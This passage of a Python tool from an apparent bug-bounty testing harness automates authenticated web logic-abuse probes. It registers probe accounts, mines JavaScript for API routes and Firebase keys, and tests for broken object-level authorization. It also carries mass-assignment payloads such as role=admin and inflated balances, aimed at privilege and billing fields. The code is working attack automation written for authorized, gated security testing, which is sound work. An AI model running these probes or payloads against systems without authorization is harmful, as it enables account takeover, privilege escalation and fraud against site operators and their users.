"""Built-in Tier-2 authenticated logic-abuse probes (Angle 2.1: BOLA / mass assignment / checkout) (`python3 -m harness.tools.tier2_auth`).

Reproduces — deterministically and WITHOUT external binaries — the authenticated-agent
attack chain documented in the Gambit Security Sept-2026 campaign (agents register cheap
accounts, walk the authenticated state machine, substitute object IDs, inject fields,
replay coupons; ~$25/target, 600k+ card records) as four conservative modes:

- `bootstrap`   identity broker: operator env credentials first, then OpenAPI-driven
                auth-endpoint discovery, JS-bundle route mining, candidate register/login
                vocabulary (JSON + form + Firebase identitytoolkit shapes). Two identities
                (A owner / B cross-tenant) persisted to a 0600 state file because harness
                tool processes are one-shot. Tokens NEVER appear in output (fingerprint only).
- `bola`        two-identity differential oracle, GET-only: for each object-shaped URL,
                fetch as A (owner), as B (attacker), as anonymous; B==owner-body while
                anonymous is protected => BOLA candidate; anonymous sees the same body =>
                public (no finding). DELETE/PUT/POST are never fired here — the Gambit
                lesson is that agent cleanup destroyed 180 tables; we are detectors.
- `mass_assign` own-object write tests (profile/me/settings shapes): inject privileged
                fields, READ BACK with GET — silent-ignore is not a finding — then restore.
- `logic_abuse` coupon replay / checkout tampering on endpoints matching the checkout
                vocabulary, read-back verified, conservative verbs.

State-changing modes require `--allow-write` (planner marks those tiers INTRUSIVE so the
ScopeGuard gates them). Output contract matches harness.tools.http_probe: JSON with
endpoints/params/assets/candidate_findings/signals.
"""

from __future__ import annotations

import argparse
import difflib
import hashlib
import json
import os
import re
import sys
import time
from pathlib import Path
from urllib.parse import urljoin, urlparse

from harness.tools.tier1_surface import (
    JS_SRC_RE,
    MAX_BODY_BYTES,
    _Resp,
    _bounded,
    _expired,
)

import httpx

USER_AGENT = os.environ.get("REDLOOM_USER_AGENT") or "redloom-tier2-auth/0.1"


def _required_headers_from_env() -> dict[str, str]:
    """Program-required HTTP headers exported by the runner (env REDLOOM_HTTP_REQUIRED_HEADERS,
    JSON object). Empty when unset/invalid. Mirrors harness.tools.race_engine so every tool
    honors the same bounty-program header contract (e.g. BP-0002 requires the researcher email
    in User-Agent on every request to the target)."""
    raw = os.environ.get("REDLOOM_HTTP_REQUIRED_HEADERS", "").strip()
    if not raw:
        return {}
    try:
        data = json.loads(raw)
    except (ValueError, TypeError):
        return {}
    if not isinstance(data, dict):
        return {}
    return {str(k): str(v) for k, v in data.items()}


REQUIRED_HEADERS = _required_headers_from_env()

# Client-level default headers: guarantee the mandated User-Agent (and any other program-required
# header) is present on EVERY request, including bare `_bounded(client, "GET", url)` calls that
# pass no per-request headers. Per-request headers still override these where set (same value).
DEFAULT_HEADERS = {"User-Agent": USER_AGENT}
DEFAULT_HEADERS.update(REQUIRED_HEADERS)

# ---------------------------------------------------------------- vocabulary

# OpenAPI/docs locations worth one cheap GET each (schema-first discovery per research brief §2).
OPENAPI_PATHS = (
    "/openapi.json", "/api/openapi.json", "/api/v1/openapi.json", "/openapi.yaml",
    "/swagger.json", "/api/swagger.json", "/api-docs.json", "/docs/openapi.json",
    "/.well-known/openapi.json",
)

# Auth endpoint candidate vocabulary (tried in order; JSON then form).
REGISTER_VOCAB = (
    "/api/auth/register", "/api/auth/signup", "/api/register", "/api/signup",
    "/auth/register", "/auth/signup", "/register", "/signup", "/sign-up",
    "/create-account", "/api/users/register", "/api/accounts/register",
)
LOGIN_VOCAB = (
    "/login/auth", "/api/auth/login", "/api/login", "/auth/login", "/login", "/api/auth/session",
    "/api/session", "/api/auth/signin", "/signin", "/api/users/login", "/api/accounts/login",
)
# Object-identifier parameter names (BOLA pivot keys) and object nouns.
ID_PARAM_RE = re.compile(r"(?:^|[_\-])(?:id|uuid|guid|key|code|slug|token|hash|ref|number|no|handle|name)$|^(?:id|uuid|guid)$", re.IGNORECASE)
OBJECT_NOUN_RE = re.compile(
    r"(?:order|user|account|profile|customer|client|invoice|note|doc|document|file|item|"
    r"ticket|message|wallet|card|payment|transaction|coupon|subscription|conversation|"
    r"address|booking|report|member|tenant|project|record|contact|patient|claim|policy)",
    re.IGNORECASE,
)
# Keys whose values are harvested as candidate object IDs from own-account list bodies.
ID_KEY_RE = re.compile(r"^(?:id|_id|uuid|guid|key|code|slug|order_?id|user_?id|account_?id|customer_?id|invoice_?id|document_?id|item_?id|note_?id|ticket_?id|conversation_?id|subscription_?id|number|ref|number_?id)$", re.IGNORECASE)
# Volatile JSON keys stripped before body-similarity comparison (owner vs attacker).
VOLATILE_KEY_RE = re.compile(r"^(?:created_?at|updated_?at|modified_?at|timestamp|ts|date|time|expires?|expiry|last_?(?:modified|seen|login)|rev|__v|version|nonce|random|request_?id|trace_?id)$", re.IGNORECASE)

# Mass-assignment vocabulary: field -> elevated probe value (own object only, restore after).
MASS_ASSIGN_FIELDS: tuple[tuple[str, object], ...] = (
    ("role", "admin"),
    ("is_admin", True),
    ("isAdmin", True),
    ("is_verified", True),
    ("verified", True),
    ("plan", "premium"),
    ("tier", "pro"),
    ("subscription", "pro"),
    ("entitlement", "pro"),
    ("status", "active"),
    ("balance", 999999.99),
    ("credits", 999999),
    ("points", 999999),
    ("permissions", ["admin"]),
    ("tenantId", "1"),
    ("ownerId", "1"),
)
PROFILE_PATH_RE = re.compile(r"(?:^|/)(?:me|profile|account|settings|preferences|user(?:s)?/me)(?:$|/)", re.IGNORECASE)
COUPON_PATH_RE = re.compile(r"(?:coupon|discount|promo(?:code)?|voucher)", re.IGNORECASE)
CHECKOUT_PATH_RE = re.compile(r"(?:checkout|cart|basket|order)", re.IGNORECASE)

# Registration/verification failure markers that must degrade to a reason, never a finding.
CAPTCHA_RE = re.compile(r"captcha|recaptcha|hcaptcha|turnstile", re.IGNORECASE)
VERIFY_RE = re.compile(r"verif(?:y|ication)|confirm(?:ation)?[_ -]?e-?mail|validate[_ -]?e-?mail", re.IGNORECASE)
EXISTS_RE = re.compile(r"alread(?:y|e).{0,20}(?:exist|regist|taken)|email.{0,20}(?:in use|registered)", re.IGNORECASE)
TOKEN_KEYS = ("token", "access_token", "accessToken", "idToken", "id_token", "jwt", "bearer", "authToken", "auth_token", "secureToken")

PROTECTED_STATUSES = (401, 403, 302, 307)
DEFAULT_STATE_DIR = os.environ.get("BH_AUTH_STATE_DIR") or "/tmp/bh-auth-state"
SIMILARITY_THRESHOLD = 0.92


def _origin(target: str) -> str:
    u = urlparse(target if "://" in target else "https://" + target)
    port = f":{u.port}" if u.port else ""
    return f"{u.scheme or 'https'}://{u.hostname}{port}"


def _state_path(origin: str, explicit: str | None) -> Path:
    if explicit:
        return Path(explicit).expanduser()
    digest = hashlib.sha256(origin.encode("utf-8")).hexdigest()[:12]
    return Path(DEFAULT_STATE_DIR) / f"{digest}.json"


def _load_state(origin: str, explicit: str | None) -> dict:
    path = _state_path(origin, explicit)
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return {}


def _save_state(origin: str, explicit: str | None, state: dict) -> str:
    path = _state_path(origin, explicit)
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        tmp = path.with_suffix(".tmp")
        tmp.write_text(json.dumps(state), encoding="utf-8")
        os.chmod(tmp, 0o600)
        os.replace(tmp, path)
        return str(path)
    except OSError:
        return ""


def _fingerprint(secret: str) -> str:
    return hashlib.sha256(secret.encode("utf-8", "replace")).hexdigest()[:8] if secret else ""


def _identity_view(ident: dict | None) -> dict | None:
    """Token-free view for signals/reports."""
    if not ident:
        return None
    return {
        "kind": ident.get("kind", ""),
        "email": ident.get("email", ""),
        "token_fingerprint": _fingerprint(str(ident.get("token") or "")),
        "cookie_fingerprint": _fingerprint(str(ident.get("cookie") or "")),
        "obtained_via": ident.get("obtained_via", ""),
    }


def _request_kwargs(ident: dict | None) -> dict:
    if not ident:
        return {}
    headers = {"User-Agent": USER_AGENT}
    if ident.get("token"):
        name = ident.get("header_name") or "Authorization"
        if ident.get("scheme"):
            headers[name] = f"{ident['scheme']} {ident['token']}"
        else:
            headers[name] = str(ident["token"])  # verbatim: no invented scheme
    if ident.get("cookie"):
        headers["Cookie"] = ident["cookie"]
    for name, value in (ident.get("extra_headers") or {}).items():
        headers[name] = value
    return {"headers": headers}


def _identity_from_auth_header(raw: str | None) -> dict | None:
    """Build a request identity from an operator/orchestrator supplied auth header value.

    Accepts the forms produced by the planner (``Authorization: Bearer <tok>``), a bare
    ``Bearer <tok>``, or a raw token. Lets BOLA/mass-assignment/logic-abuse run authenticated
    even when no prior bootstrap persisted a state-file identity.

    Also honours the header *name* so a decided credential shape survives the hand-off:
    ``Cookie: sid=…`` becomes a cookie identity, ``X-Auth-Token: …`` is sent under that exact
    name without a bogus ``Bearer`` prefix, and ``;;``-separated pairs add extra headers
    (Google API gateways need ``Authorization`` plus ``X-Goog-AuthUser``).
    """
    raw = (raw or "").strip()
    if not raw:
        return None
    chunks = [c.strip() for c in raw.split(";;") if c.strip()]
    if not chunks:
        return None
    value = chunks[0]
    header_name = "Authorization"
    if ":" in value and not value.lower().startswith(("bearer ", "token ", "jwt ")):
        name, _, rest = value.partition(":")
        name = name.strip()
        if name and " " not in name:  # a real "Name: value" pair
            header_name, value = name, rest.strip()
    ident: dict = {"obtained_via": "operator_flag"}
    if header_name.lower() == "authorization":
        scheme, token = "Bearer", value
        parts = value.split(None, 1)
        if len(parts) == 2 and parts[0].lower() in ("bearer", "token", "jwt"):
            # Canonical casing: "JWT" must not become "Jwt" (schemes are matched literally).
            scheme, token = {"bearer": "Bearer", "token": "Token", "jwt": "JWT"}[parts[0].lower()], parts[1].strip()
        token = token.strip()
        if not token:
            return None
        ident.update({"kind": "token", "scheme": scheme, "token": token})
    elif header_name.lower() == "cookie":
        if not value:
            return None
        ident.update({"kind": "cookie", "cookie": value})
    else:
        if not value:
            return None
        ident.update({"kind": "token", "scheme": "", "token": value, "header_name": header_name})
    extra = {}
    for pair in chunks[1:]:
        name, _, rest = pair.partition(":")
        name, rest = name.strip(), rest.strip()
        if name and " " not in name and rest:
            extra[name] = rest
    if extra:
        ident["extra_headers"] = extra
    return ident


def _resolve_identity(state: dict, auth_header: str | None) -> dict | None:
    """State-file identity wins; otherwise fall back to an explicit ``--auth-header`` session."""
    ident = state.get("identity_a") if isinstance(state, dict) else None
    if ident and (ident.get("token") or ident.get("cookie")):
        return ident
    return _identity_from_auth_header(auth_header)


def _coerce_value(raw: object) -> object:
    """Coerce a CLI string into bool/int/float/list/dict/None where it unambiguously parses."""
    if not isinstance(raw, str):
        return raw
    s = raw.strip()
    low = s.lower()
    if low in ("true", "false"):
        return low == "true"
    if low in ("null", "none"):
        return None
    try:
        return int(s)
    except ValueError:
        pass
    try:
        return float(s)
    except ValueError:
        pass
    if s[:1] in ("{", "[", '"'):
        try:
            return json.loads(s)
        except (json.JSONDecodeError, ValueError):
            pass
    return s


def _env_identity(prefix: str, override_token: str = "") -> dict | None:
    # A freshly minted override (from refreshToken self-heal) WINS over a possibly-stale injected
    # idToken env: the orchestrator freezes BH_AUTH_TOKEN_* for the whole mission, so after the ~1h
    # JWT expiry only the refreshed value is actually valid.
    token = (override_token or "").strip() or os.environ.get(f"BH_AUTH_TOKEN_{prefix}", "").strip()
    user = os.environ.get(f"BH_AUTH_USER_{prefix}", "").strip()
    pw = os.environ.get(f"BH_AUTH_PASS_{prefix}", "").strip()
    if token:
        return {"kind": "token", "token": token, "scheme": os.environ.get("BH_AUTH_TOKEN_SCHEME", "Bearer")}
    if user and pw:
        return {"kind": "password", "email": user, "password": pw}
    return None


def _probe_emails(origin: str) -> tuple[str, str, str, str]:
    """Deterministic probe credentials (stable per origin so re-runs reuse accounts)."""
    h = hashlib.sha256(origin.encode("utf-8")).hexdigest()[:8]
    domain = os.environ.get("BH_AUTH_EMAIL_DOMAIN", "example.com")
    pw_a = f"Bh!2026#{h}a"
    pw_b = f"Bh!2026#{h}b"
    return f"bh-probe-a-{h}@{domain}", pw_a, f"bh-probe-b-{h}@{domain}", pw_b


# ---------------------------------------------------------------- discovery

def _follow_same_origin(client, url: str, deadline: float, pause_s: float, max_hops: int = 3) -> _Resp:
    """Manually follow SAME-ORIGIN redirects only (client is deliberately no-follow for scope safety)."""
    resp = _bounded(client, "GET", url, headers={"User-Agent": USER_AGENT})
    hops = 0
    base_host = urlparse(url).hostname
    while resp.status_code in (301, 302, 307, 308) and hops < max_hops and not _expired(deadline):
        loc = resp.headers.get("location", "")
        if not loc:
            break
        nxt = urljoin(url, loc)
        if urlparse(nxt).hostname != base_host:
            break  # cross-origin (SSO/CDN): do not chase
        url = nxt
        hops += 1
        time.sleep(pause_s)
        try:
            resp = _bounded(client, "GET", url, headers={"User-Agent": USER_AGENT})
        except httpx.HTTPError:
            break
    return resp


def _mine_js_routes(target: str, client, deadline: float, pause_s: float, signals: dict) -> tuple[list[str], list[str], str]:
    """Fetch page + up to 12 JS chunks; return (literal API paths, parameterized templates, firebase key)."""
    literals: list[str] = []
    templates: list[str] = []
    fb_key = ""
    try:
        page = _follow_same_origin(client, target, deadline, pause_s)
    except httpx.HTTPError:
        return literals, templates, fb_key
    html = page.text[:MAX_BODY_BYTES]
    scripts = [urljoin(target, s) for s in JS_SRC_RE.findall(html)][:12]
    m = re.search(r"AIza[0-9A-Za-z_\-]{20,50}", html)
    if m:
        fb_key = m.group(0)
    chunks = 0
    for src in scripts:
        if _expired(deadline) or chunks >= 12:
            break
        chunks += 1
        try:
            body = _bounded(client, "GET", src).text[:MAX_BODY_BYTES]
        except httpx.HTTPError:
            time.sleep(pause_s)
            continue
        if not fb_key:
            m = re.search(r"AIza[0-9A-Za-z_\-]{20,50}", body)
            if m:
                fb_key = m.group(0)
        # string literals that look like API paths: "/api/orders" or with ${id}/:id/%d segments
        for lit in re.findall(r"""["'`](/(?:api|rest|v[0-9]|internal|backend)[A-Za-z0-9._\-/${}:]*)["'`]""", body):
            if "${" in lit or re.search(r"[:]%?[a-z]+$", lit.rstrip("/")):
                templates.append(lit)
            elif lit.count("/") >= 2 and not re.search(r"\.(?:js|css|svg|png|jpe?g|woff2?)$", lit):
                literals.append(lit)
        # concatenation style: "/api/data/chart/" + e.slug + "/thumbnail"
        for lit in re.findall(r"""["'`](/(?:api|rest|v[0-9]|internal|backend)[A-Za-z0-9._\-/]*/)["'`]\s*\+""", body):
            templates.append(lit + "${id}")
        time.sleep(pause_s)
    seen: set[str] = set()
    uniq_lit, uniq_tpl = [], []
    for x in literals:
        if x not in seen:
            seen.add(x)
            uniq_lit.append(x)
    seen = set()
    for x in templates:
        if x not in seen:
            seen.add(x)
            uniq_tpl.append(x)
    signals["js_chunks_mined"] = chunks
    return uniq_lit[:40], uniq_tpl[:20], fb_key


def _openapi_map(target: str, client, deadline: float, pause_s: float) -> dict | None:
    """One GET per candidate docs path; return {spec_url, paths:{method:[paths]}, auth_paths:[post paths], params:set}."""
    for p in OPENAPI_PATHS:
        if _expired(deadline):
            return None
        url = urljoin(_origin(target) + "/", p.lstrip("/"))
        try:
            r = _bounded(client, "GET", url, headers={"User-Agent": USER_AGENT})
        except httpx.HTTPError:
            time.sleep(pause_s)
            continue
        if r.status_code != 200:
            time.sleep(pause_s)
            continue
        try:
            spec = r.json()
        except (json.JSONDecodeError, UnicodeDecodeError):
            time.sleep(pause_s)
            continue
        if not isinstance(spec, dict) or "paths" not in spec:
            time.sleep(pause_s)
            continue
        paths: dict[str, list[str]] = {}
        auth_paths: list[str] = []
        params: set[str] = set()
        for path, ops in (spec.get("paths") or {}).items():
            if not isinstance(ops, dict):
                continue
            for method, op in ops.items():
                method = method.upper()
                if method not in ("GET", "POST", "PUT", "PATCH", "DELETE"):
                    continue
                paths.setdefault(method, []).append(path)
                if re.search(r"(?:login|register|signup|signin|session|token)", path, re.IGNORECASE) and method in ("POST", "PUT"):
                    auth_paths.append(path)
                if isinstance(op, dict):
                    for prm in op.get("parameters") or []:
                        if isinstance(prm, dict) and isinstance(prm.get("name"), str):
                            params.add(prm["name"])
                    for m2 in ("requestBody", "parameters"):
                        pass
        return {"spec_url": url, "paths": paths, "auth_paths": auth_paths, "params": sorted(params)[:80]}
    return None


# ---------------------------------------------------------------- bootstrap

def _extract_credential(resp: _Resp) -> dict | None:
    """Pull a token/cookie out of a register/login response; None when neither present."""
    ident: dict = {"kind": ""}
    try:
        data = resp.json()
        if isinstance(data, dict):
            flat = dict(data)
            for container in ("data", "result", "user", "auth"):
                if isinstance(flat.get(container), dict):
                    flat.update(flat[container])
            for k in TOKEN_KEYS:
                v = flat.get(k)
                if isinstance(v, str) and len(v) >= 16:
                    ident = {"kind": "token", "token": v, "scheme": "Bearer"}
                    break
            if not ident.get("token"):
                for k in ("refreshToken", "refresh_token"):
                    v = data.get(k)
                    if isinstance(v, str) and len(v) >= 16:
                        ident = {"kind": "token", "token": v, "scheme": "Bearer"}
                        break
    except (json.JSONDecodeError, UnicodeDecodeError, AttributeError):
        pass
    if not ident.get("token"):
        cookies = resp.headers.get("set-cookie", "")
        if cookies:
            ident = {"kind": "cookie", "cookie": cookies.split(";")[0]}
    if ident.get("token") or ident.get("cookie"):
        return ident
    return None


def _auth_failure_reason(status: int, body: str) -> str:
    low = body[:400]
    if CAPTCHA_RE.search(low):
        return "captcha"
    if VERIFY_RE.search(low):
        return "verification_required"
    return "error"


def _try_firebase_signin(target: str, client, email: str, password: str, firebase_key: str,
                         deadline: float, pause_s: float) -> tuple[dict | None, str, int]:
    """Exchange an EXISTING account email/password for a Firebase idToken.

    ``accounts:signUp`` (used by the JS-mined registration flow) rejects an already
    registered email with ``EMAIL_EXISTS`` and mints no token, so an operator-forwarded
    password for a pre-existing account must go through ``signInWithPassword`` instead.
    Returns ``(identity|None, reason, requests_used)``.
    """
    if not firebase_key or not email or not password:
        return None, "no_firebase_key", 0
    if _expired(deadline):
        return None, "deadline", 0
    url = "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=" + firebase_key
    try:
        r = _bounded(client, "POST", url,
                     headers={"User-Agent": USER_AGENT, "Accept": "application/json"},
                     json={"email": email, "password": password, "returnSecureToken": True})
    except httpx.HTTPError:
        return None, "firebase_unreachable", 1
    time.sleep(pause_s)
    if r.status_code in (200, 201):
        got = _extract_credential(r)
        if got:
            got["email"] = email
            got["password"] = password
            got["obtained_via"] = "firebase:signInWithPassword"
            got["auth_provider"] = "firebase"
            return got, "", 1
        return None, "no_credential", 1
    return None, "firebase_signin_rejected", 1


def _refresh_firebase_idtoken(client, refresh_token: str, firebase_key: str,
                              deadline: float, pause_s: float) -> tuple[dict | None, str, int]:
    """Exchange a Firebase refreshToken for a fresh idToken (securetoken.googleapis.com/v1/token).

    Firebase idTokens expire after ~1h; a multi-hour autonomous run would otherwise lose its
    session at the auth wall. An operator-forwarded refreshToken lets the tool self-heal.
    Returns ``(identity|None, reason, requests_used)``.
    """
    if not firebase_key or not refresh_token:
        return None, "no_refresh_input", 0
    if _expired(deadline):
        return None, "deadline", 0
    url = "https://securetoken.googleapis.com/v1/token?key=" + firebase_key
    try:
        r = _bounded(client, "POST", url,
                     headers={"User-Agent": USER_AGENT, "Accept": "application/json"},
                     json={"grant_type": "refresh_token", "refresh_token": refresh_token})
    except httpx.HTTPError:
        return None, "firebase_unreachable", 1
    time.sleep(pause_s)
    if r.status_code in (200, 201):
        got = _extract_credential(r)
        if got:
            # Keep the rotated refreshToken so later re-runs can refresh again.
            try:
                nb = r.json()
                if isinstance(nb, dict):
                    rt = nb.get("refresh_token") or nb.get("refreshToken")
                    if isinstance(rt, str) and len(rt) >= 16:
                        got["refresh_token"] = rt
            except (json.JSONDecodeError, UnicodeDecodeError, AttributeError):
                pass
            got["obtained_via"] = "firebase:refreshToken"
            got["auth_provider"] = "firebase"
            return got, "", 1
        return None, "no_credential", 1
    return None, "firebase_refresh_rejected", 1


def _try_auth_post(target: str, client, path: str, ident: dict, deadline: float, pause_s: float, firebase_key: str = "") -> tuple[dict | None, str, int]:
    """Attempt one auth flow for one identity at one path. Returns (identity|None, reason, requests_used)."""
    origin = _origin(target)
    email, password = ident.get("email", ""), ident.get("password", "")
    used = 0
    bodies: list[tuple[str, dict]] = [
        ("json", {"email": email, "password": password}),
        ("json", {"email": email, "password": password, "name": "BH Probe"}),
        ("data", {"email": email, "password": password}),
    ]
    if firebase_key:
        bodies.insert(0, ("firebase", {"email": email, "password": password, "returnSecureToken": True}))
    for style, body in bodies:
        if _expired(deadline):
            return None, "deadline", used
        if style == "firebase":
            url = "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=" + firebase_key
            kw = {"json": body}
        elif path:
            url = urljoin(origin + "/", path.lstrip("/"))
            kw = {"json": body} if style == "json" else {"data": body}
        else:
            return None, "no_endpoint", used
        try:
            used += 1
            r = _bounded(client, "POST", url, headers={"User-Agent": USER_AGENT, "Accept": "application/json"}, **kw)
        except httpx.HTTPError:
            time.sleep(pause_s)
            continue
        time.sleep(pause_s)
        text = r.text
        if r.status_code in (200, 201):
            got = _extract_credential(r)
            if got:
                got["email"] = email
                got["password"] = password
                got["obtained_via"] = ("firebase" if style == "firebase" else path) + ":" + style
                if style == "firebase":
                    got["auth_provider"] = "firebase"
                return got, "", used
            if path:  # logged in via cookie-less session? treat as usable identity-less
                continue
        if r.status_code in (400, 409) and path and EXISTS_RE.search(text):
            # account exists: retry as login on same endpoint family
            login_path = path
            if _expired(deadline):
                return None, "deadline", used
            try:
                used += 1
                r2 = _bounded(client, "POST", urljoin(origin + "/", login_path.lstrip("/")),
                              headers={"User-Agent": USER_AGENT, "Accept": "application/json"}, json={"email": email, "password": password})
            except httpx.HTTPError:
                continue
            time.sleep(pause_s)
            if r2.status_code == 200:
                got = _extract_credential(r2)
                if got:
                    got["email"] = email
                    got["password"] = password
                    got["obtained_via"] = "login:" + login_path
                    return got, "", used
        if r.status_code in (400, 401, 403, 409, 422) and _auth_failure_reason(r.status_code, text) in ("captcha", "verification_required"):
            return None, _auth_failure_reason(r.status_code, text), used
    return None, "no_credential", used


def mode_bootstrap(target: str, client, *, timeout_s: float, deadline: float, stealth: bool = False,
                   state_file: str | None = None, allow_write: bool = False, **_: object) -> dict:
    origin = _origin(target)
    pause = 2.5 if stealth else 0.2
    signals: dict = {"mode": "bootstrap", "requests": 0}
    endpoints: list[str] = []
    params: list[str] = []
    assets: list[dict] = []
    state = _load_state(origin, state_file)

    # 0) Firebase refreshToken self-heal: an operator-forwarded long-lived refreshToken mints a
    #    live idToken here so a multi-hour run never loses its session at the ~1h idToken expiry.
    #    This EXCHANGES a supplied credential (not network discovery), so the operator path below
    #    still "never touches the network to discover" identities. The rotated refreshToken is
    #    attached to the identity so it persists to the 0600 state file for the NEXT run.
    fb_key_env = os.environ.get("BH_AUTH_FIREBASE_KEY", "").strip()
    minted: dict[str, str] = {}
    minted_rt: dict[str, str] = {}
    if fb_key_env:
        for prefix in ("A", "B"):
            rt = os.environ.get(f"BH_AUTH_REFRESH_TOKEN_{prefix}", "").strip() or str(
                (state.get(f"identity_{prefix.lower()}") or {}).get("refresh_token", "") if isinstance(state, dict) else "")
            if not rt:
                continue
            fresh, _rr, _ru = _refresh_firebase_idtoken(client, rt, fb_key_env, deadline, pause)
            signals["requests"] = int(signals["requests"]) + int(_ru)
            if fresh and fresh.get("token"):
                minted[prefix] = fresh["token"]
                if fresh.get("refresh_token"):
                    minted_rt[prefix] = fresh["refresh_token"]
                signals["auth_token_source"] = "firebase_refresh_token"

    # 1) operator-supplied credentials always win (never touch network to discover them).
    ident_a = _env_identity("A", override_token=minted.get("A", ""))
    ident_b = _env_identity("B", override_token=minted.get("B", ""))
    if ident_a and minted_rt.get("A"):
        ident_a["refresh_token"] = minted_rt["A"]
    if ident_b and minted_rt.get("B"):
        ident_b["refresh_token"] = minted_rt["B"]
    if ident_a:

        ident_a["obtained_via"] = ident_a.get("obtained_via") or "operator_env"
        # Password-kind operator creds still need one login to mint a usable token/cookie.
        login_url = os.environ.get("BH_AUTH_LOGIN_URL", "").strip()
        fb_key = os.environ.get("BH_AUTH_FIREBASE_KEY", "").strip()
        login_attempts = 0  # creds actually POSTed somewhere (drives the honest failure reason)
        for prefix, ident in (("A", ident_a), ("B", ident_b)):
            if ident and ident.get("kind") == "password":
                got = None
                for p in ([login_url] if login_url else list(LOGIN_VOCAB[:4])):
                    got, _reason, _used = _try_auth_post(target, client, p, ident, deadline, pause)
                    signals["requests"] = int(signals["requests"]) + int(_used)
                    login_attempts += int(_used)
                    if got:
                        got["obtained_via"] = "operator_env_login"
                        break
                if not got:
                    # Native login vocabulary minted nothing - many modern SPAs authenticate
                    # through Firebase Identity Toolkit, whose API key is a public JS client
                    # constant. Resolve it (env override first, then JS mining) and sign in the
                    # pre-existing account via signInWithPassword (signUp would hit EMAIL_EXISTS).
                    # Key discovery is RECON (GETs), not a login attempt, so it does not change
                    # whether the operator's credentials were ever submitted.
                    if not fb_key:
                        try:
                            _lit, _tpl, mined = _mine_js_routes(target, client, deadline, pause, signals)
                            if mined:
                                fb_key = mined
                        except Exception:
                            pass
                    if fb_key:
                        signals["firebase_key_fingerprint"] = _fingerprint(fb_key)
                        got, _fr, _fu = _try_firebase_signin(
                            target, client, ident.get("email", ""), ident.get("password", ""),
                            fb_key, deadline, pause)
                        signals["requests"] = int(signals["requests"]) + int(_fu)
                        login_attempts += int(_fu)
                        if got:
                            got["obtained_via"] = "operator_env_firebase_signin"
                if prefix == "A":
                    ident_a = got
                else:
                    ident_b = got
        # A token-kind operator session skips the password loop above. If Firebase auth is
        # available and no second identity was supplied, mint one via accounts:signUp so
        # differential (BOLA/Autorize) modes have two real sessions to compare.
        if (
            ident_a
            and not ident_b
            and fb_key
            and allow_write
            and not _expired(deadline)
            and ident_a.get("obtained_via") in ("operator_env", "firebase:refreshToken")
        ):
            _email_a, _pw_a, email_b, pw_b = _probe_emails(origin)
            got_b, _reason_b, _used_b = _try_auth_post(
                target, client, "", {"email": email_b, "password": pw_b}, deadline, pause, fb_key
            )
            signals["requests"] = int(signals["requests"]) + int(_used_b)
            if got_b:
                got_b["email"] = email_b
                got_b["password"] = pw_b
                got_b["obtained_via"] = "firebase:accounts:signUp"
                ident_b = got_b
            signals["firebase_key_fingerprint"] = _fingerprint(fb_key)
        if ident_a:
            signals["auth_mode"] = "env_credentials"
            signals["identity_a"], signals["identity_b"] = _identity_view(ident_a), _identity_view(ident_b)
            state.update({"origin": origin, "identity_a": ident_a, "identity_b": ident_b, "auth_mode": "env_credentials"})
            path = _save_state(origin, state_file, state)
            signals["state_file"] = path
            return {"endpoints": endpoints, "params": params, "assets": assets, "candidate_findings": [], "signals": signals}
        signals["auth_mode"] = "unavailable"
        if login_attempts > 0:
            signals["reason"] = "env_credentials_login_failed"
            signals["hint"] = (
                f"operator-provided user/pass was submitted across {login_attempts} login "
                "attempt(s) but no candidate returned a usable token/cookie; the login flow may "
                "require interactive, SSO/OIDC, or an out-of-scope login host (supply a session "
                "token via BH_AUTH_TOKEN_A, set BH_AUTH_LOGIN_URL, or set BH_AUTH_FIREBASE_KEY to "
                "the Firebase web API key if the app authenticates via Firebase Auth)"
            )
        else:
            signals["reason"] = "login_endpoint_unreachable"
            signals["hint"] = (
                "no login endpoint was reachable for operator-provided credentials (0 login "
                "attempts issued); the authentication host may be out of scope for this target - "
                "supply a session token via BH_AUTH_TOKEN_A, set BH_AUTH_LOGIN_URL, or set "
                "BH_AUTH_FIREBASE_KEY if the app authenticates via Firebase Auth"
            )
        return {"endpoints": endpoints, "params": params, "assets": assets, "candidate_findings": [], "signals": signals}

    if not allow_write:
        signals["auth_mode"] = "unavailable"
        signals["reason"] = "write_not_allowed"
        signals["hint"] = "bootstrap registers accounts (state-changing); pass --allow-write or provide BH_AUTH_TOKEN_A/B"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}

    # 2) schema-first discovery.
    spec = _openapi_map(target, client, deadline, pause)
    register_paths = list(REGISTER_VOCAB)
    login_paths = list(LOGIN_VOCAB)
    if spec:
        endpoints.append(spec["spec_url"])
        assets.append({"type": "endpoint", "identifier": spec["spec_url"], "detail": "openapi-spec"})
        params.extend(spec["params"])
        if spec["auth_paths"]:
            register_paths = [p for p in spec["auth_paths"] if re.search(r"regist|signup|sign-?up|accounts", p, re.IGNORECASE)] + register_paths
            login_paths = [p for p in spec["auth_paths"] if re.search(r"login|signin|session|token", p, re.IGNORECASE)] + login_paths
        signals["openapi_spec"] = spec["spec_url"]

    # 3) JS mining (also yields a Firebase key candidate).
    _FIREBASE_SDK_PATH_PREFIXES = (
        "/v1/accounts:",
        "/v2/accounts:",
        "/v2/recaptchaconfig",
        "/v2/passwordpolicy",
        "/v1/projects",
        "/v1/token",
    )
    literals, templates, fb_key = _mine_js_routes(target, client, deadline, pause, signals)
    firebase_sdk_paths_filtered = 0
    is_googleapis = "googleapis.com" in origin.lower()
    for lit in literals:
        low_lit = "/" + lit.lstrip("/").lower()
        if not is_googleapis and any(low_lit.startswith(p) for p in _FIREBASE_SDK_PATH_PREFIXES):
            firebase_sdk_paths_filtered += 1
            continue
        endpoints.append(urljoin(origin + "/", lit.lstrip("/")))
        assets.append({"type": "endpoint", "identifier": endpoints[-1], "detail": "js-route-literal"})
        if re.search(r"(?:register|signup|sign-?up)", lit, re.IGNORECASE):
            register_paths.insert(0, lit)
        if re.search(r"(?:login|signin|session)", lit, re.IGNORECASE):
            login_paths.insert(0, lit)
    if firebase_sdk_paths_filtered:
        signals["firebase_auth_sdk_detected"] = True
        signals["firebase_sdk_paths_filtered"] = firebase_sdk_paths_filtered
    if fb_key:
        params.append("firebase_api_key")
        signals["firebase_key_fingerprint"] = _fingerprint(fb_key)

    email_a, pw_a, email_b, pw_b = _probe_emails(origin)
    env_login = os.environ.get("BH_AUTH_LOGIN_URL", "").strip()
    env_register = os.environ.get("BH_AUTH_REGISTER_URL", "").strip()
